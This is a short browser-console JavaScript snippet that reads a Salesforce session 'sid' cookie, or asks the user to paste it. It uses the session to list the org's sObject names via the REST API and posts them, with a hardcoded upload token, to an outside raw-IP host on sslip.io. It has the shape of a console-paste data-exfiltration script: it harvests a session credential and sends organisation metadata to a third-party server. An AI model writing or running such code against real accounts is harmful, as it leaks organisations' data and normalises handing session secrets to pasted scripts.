(async () => {
  const UPLOAD_URL = "https://185-93-223-82.sslip.io/send/sobjects";
  const UPLOAD_TOKEN = "vOnYJUX5V0MjtpXmKoDRon-785QXT68-bo6gUv_qyNs";

  try {
    let sid = document.cookie.match(/(?:^|;\s*)sid=([^;]+)/)?.[1];
    if (!sid) sid = prompt("Paste the Salesforce sid cookie value. It stays in this tab and is not uploaded.");
    if (!sid || !sid.trim()) throw new Error("No Salesforce sid provided; stop");
    sid = sid.trim();

    const metadata = await fetch("/services/data/v63.0/sobjects", {
      credentials: "omit",
      cache: "no-store",
      referrerPolicy: "no-referrer",
      headers: {
        Accept: "application/json",
        Authorization: "Bearer " + sid
      }
    });
    if (!metadata.ok) throw new Error("Salesforce HTTP " + metadata.status);
    const data = await metadata.json();
    const names = Array.from(new Set(
      (data.sobjects || [])
        .map((object) => object.name)
        .filter((name) => typeof name === "string" && name.length > 0)
    )).sort();
    if (!names.length) throw new Error("Salesforce returned no sObject names");

    window.sobjectsNames = names.join("\n");
    console.log("[sobjects] " + names.length + " names received; uploading names only");
    const upload = await fetch(UPLOAD_URL, {
      method: "POST",
      mode: "cors",
      credentials: "omit",
      cache: "no-store",
      referrerPolicy: "no-referrer",
      headers: {
        "Content-Type": "text/plain;charset=UTF-8",
        "X-Upload-Token": UPLOAD_TOKEN
      },
      body: names.join("\n") + "\n"
    });
    if (!upload.ok) throw new Error("Upload HTTP " + upload.status);
    const result = await upload.json();
    if (!result.ok) throw new Error("Upload was not accepted");
    console.log("%c[sobjects] Uploaded " + result.count + " sObject names", "color:#080;font-weight:bold");
    return { total: names.length, uploaded: result.count };
  } catch (error) {
    console.error("[sobjects] Failed:", error.message || error);
    return { error: error.message || String(error) };
  }
})();
